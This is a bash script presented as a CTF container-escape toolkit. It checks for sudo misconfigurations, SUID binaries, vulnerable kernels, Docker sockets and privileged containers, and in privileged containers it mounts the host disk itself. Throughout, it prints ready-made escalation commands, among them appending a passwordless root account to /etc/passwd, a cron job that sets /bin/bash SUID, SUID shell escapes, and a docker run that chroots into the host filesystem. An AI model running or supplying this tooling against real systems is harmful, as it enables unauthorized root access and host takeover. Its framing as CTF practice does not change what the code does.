#!/bin/bash
# =============================================================================
# ctf_escape_pro.sh - Complete CTF Container Escape Professional Toolkit
# container-escape-arsenal v1.0.0
#
# Attack Chain: User -> Container Root -> Host User -> Host Root
# =============================================================================

set -euo pipefail

# Color output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
CYAN='\033[0;36m'
NC='\033[0m'

print_status()  { echo -e "${BLUE}[*]${NC} $1"; }
print_success() { echo -e "${GREEN}[+]${NC} $1"; }
print_error()   { echo -e "${RED}[-]${NC} $1"; }
print_warning() { echo -e "${YELLOW}[!]${NC} $1"; }
print_info()    { echo -e "${CYAN}[i]${NC} $1"; }

IN_CONTAINER=0

# ===========================================================================
#  Environment Detection
# ===========================================================================

check_environment() {
    echo ""
    print_status "Checking environment..."

    if [ -f /.dockerenv ]; then
        print_success "In Docker container"
        IN_CONTAINER=1
    elif grep -q docker /proc/1/cgroup 2>/dev/null; then
        print_success "In container (cgroup detection)"
        IN_CONTAINER=1
    else
        print_info "Not in a container"
    fi

    print_status "Current user: $(whoami) | UID: $(id -u) | GID: $(id -g)"
    print_status "Hostname: $(hostname)"
    print_status "Kernel: $(uname -r)"

    # Capabilities
    if command -v capsh &>/dev/null; then
        print_status "Capabilities: $(capsh --print 2>/dev/null | grep Current)"
    fi
}

# ===========================================================================
#  Phase 1: User -> Container Root
# ===========================================================================

phase1_user_to_container_root() {
    echo ""
    echo -e "${RED}════════════════════════════════════════════════════${NC}"
    echo -e "${RED}  PHASE 1: User -> Container Root${NC}"
    echo -e "${RED}════════════════════════════════════════════════════${NC}"

    # --- Sudo ---
    print_status "Checking sudo permissions..."
    if sudo -n -l 2>/dev/null | grep -q "NOPASSWD"; then
        print_success "Sudo NOPASSWD found!"
        print_info "Run: sudo su -"
        return 0
    fi

    # --- SUID Binaries ---
    print_status "Scanning SUID binaries..."
    find / -perm -4000 -type f 2>/dev/null | while read -r bin; do
        base=$(basename "$bin")
        case "$base" in
            pkexec)   print_success "pkexec found - try CVE-2021-4034" ;;
            sudo)     print_success "sudo SUID - try CVE-2021-3156" ;;
            find)     print_success "find SUID - run: find / -exec /bin/sh -p \; -quit" ;;
            vim|vi)   print_success "$base SUID - run: vim -c ':!/bin/sh'" ;;
            less|more|man) print_success "$base SUID - run it then !/bin/sh" ;;
            tee)      print_success "tee SUID - write to any file" ;;
            cp|mv)    print_success "$base SUID - overwrite /etc/passwd" ;;
            bash|sh)  print_success "Shell SUID - run: $bin -p" ;;
            *)        print_info "SUID: $bin" ;;
        esac
    done

    # --- Writable /etc/passwd ---
    if [ -w /etc/passwd ]; then
        print_success "/etc/passwd is writable!"
        print_info "Run: echo 'pwn::0:0:root:/root:/bin/bash' >> /etc/passwd && su pwn"
    fi

    # --- Kernel exploits ---
    KERNEL=$(uname -r)
    MAJOR=$(echo "$KERNEL" | cut -d. -f1)
    MINOR=$(echo "$KERNEL" | cut -d. -f2)

    print_status "Checking kernel exploits for $KERNEL..."
    if [[ "$MAJOR" -eq 5 && "$MINOR" -le 16 ]]; then
        print_success "Possible Dirty Pipe (CVE-2022-0847) - kernel 5.8-5.16"
    fi
    if [[ "$MAJOR" -le 4 ]]; then
        print_success "Old kernel - Dirty Cow (CVE-2016-5195) may apply"
    fi
}

# ===========================================================================
#  Phase 2: Container Escape
# ===========================================================================

phase2_container_escape() {
    echo ""
    echo -e "${BLUE}════════════════════════════════════════════════════${NC}"
    echo -e "${BLUE}  PHASE 2: Container Escape to Host${NC}"
    echo -e "${BLUE}════════════════════════════════════════════════════${NC}"

    if [ "$IN_CONTAINER" -eq 0 ]; then
        print_warning "Not in container - skipping escape phase"
        return 0
    fi

    # --- Privileged container ---
    if [ -w /dev ]; then
        print_success "PRIVILEGED CONTAINER DETECTED!"
        print_status "Attempting host filesystem mount..."

        mkdir -p /mnt/host
        for dev in sda vda xvda nvme0n1 hda; do
            for part in "" 1 2 3; do
                if mount /dev/${dev}${part} /mnt/host 2>/dev/null; then
                    if [ -f /mnt/host/etc/passwd ]; then
                        print_success "Host mounted at /mnt/host via /dev/${dev}${part}"
                        print_success "Run: chroot /mnt/host /bin/bash"
                        return 0
                    fi
                    umount /mnt/host 2>/dev/null
                fi
            done
        done
    fi

    # --- Docker socket ---
    if [ -S /var/run/docker.sock ]; then
        print_success "Docker socket found!"
        if command -v docker &>/dev/null; then
            print_info "Run: docker run -it --rm --privileged -v /:/host alpine chroot /host /bin/bash"
        else
            print_info "Use docker API: curl --unix-socket /var/run/docker.sock http://v1.41/containers/json"
        fi
    fi

    # --- cgroup release_agent ---
    if [ -w /sys/fs/cgroup ]; then
        print_success "Writable cgroup - CVE-2022-0492 may work"
        print_info "See: docs/cgroup-escape.md"
    fi

    # --- CAP_SYS_PTRACE ---
    if capsh --print 2>/dev/null | grep -q cap_sys_ptrace; then
        print_success "CAP_SYS_PTRACE available - process injection possible"
    fi

    # --- runc version check ---
    if command -v runc &>/dev/null; then
        RUNC_VER=$(runc --version 2>/dev/null | head -1)
        print_status "runc: $RUNC_VER"
        print_warning "Check CVE-2025-31133, CVE-2025-52565, CVE-2025-52881"
    fi

    # --- Mounts ---
    print_status "Sensitive mounts:"
    mount | grep -E "/proc|/sys|/host|/root|docker" | while read -r m; do
        print_info "  $m"
    done
}

# ===========================================================================
#  Phase 3: Host User -> Host Root
# ===========================================================================

phase3_host_root() {
    echo ""
    echo -e "${GREEN}════════════════════════════════════════════════════${NC}"
    echo -e "${GREEN}  PHASE 3: Host User -> Host Root${NC}"
    echo -e "${GREEN}════════════════════════════════════════════════════${NC}"

    if [ "$(id -u)" -eq 0 ]; then
        print_success "Already root! UID=0"
        return 0
    fi

    # Sudo
    print_status "Checking sudo..."
    SUDO_OUT=$(sudo -l 2>/dev/null || true)
    if echo "$SUDO_OUT" | grep -q "NOPASSWD"; then
        print_success "Sudo NOPASSWD available"
        print_info "Run: sudo su -"
    fi

    # Docker group
    if groups 2>/dev/null | grep -q docker; then
        print_success "User in docker group!"
        print_info "Run: docker run -it --rm --privileged -v /:/host alpine chroot /host /bin/bash"
        return 0
    fi

    # lxd group
    if groups 2>/dev/null | grep -q lxd; then
        print_success "User in lxd group!"
        print_info "Use lxd alpine image to mount host fs"
    fi

    # Writable cron
    for dir in /etc/cron.d /etc/cron.hourly /etc/cron.daily; do
        if [ -w "$dir" ] 2>/dev/null; then
            print_success "Writable cron: $dir"
            print_info "Add: echo '* * * * * root chmod 4777 /bin/bash' > $dir/pwn"
        fi
    done

    # Writable /etc/passwd
    if [ -w /etc/passwd ]; then
        print_success "Writable /etc/passwd!"
        print_info "Run: echo 'pwn::0:0:root:/root:/bin/bash' >> /etc/passwd && su pwn"
    fi

    # NFS no_root_squash
    if showmount -e localhost 2>/dev/null | grep -q no_root_squash; then
        print_success "NFS no_root_squash found!"
    fi

    # Enumerate SUID on host
    print_status "Host SUID binaries:"
    find / -perm -4000 -type f 2>/dev/null | head -10 | while read -r b; do
        print_info "  $b"
    done
}

# ===========================================================================
#  Main
# ===========================================================================

main() {
    echo ""
    echo "╔═════════════════════════════════════════════════════════╗"
    echo "║   CONTAINER ESCAPE ARSENAL  v1.0.0                    ║"
    echo "║   CTF Container Escape Professional Toolkit           ║"
    echo "║   User -> Container Root -> Host User -> Host Root    ║"
    echo "╚═════════════════════════════════════════════════════════╝"
    echo ""

    check_environment
    phase1_user_to_container_root
    phase2_container_escape
    phase3_host_root

    echo ""
    print_success "Enumeration complete! Review above for attack vectors."
    echo ""
}

if [[ "${BASH_SOURCE[0]}" == "${0}" ]]; then
    main "$@"
fi
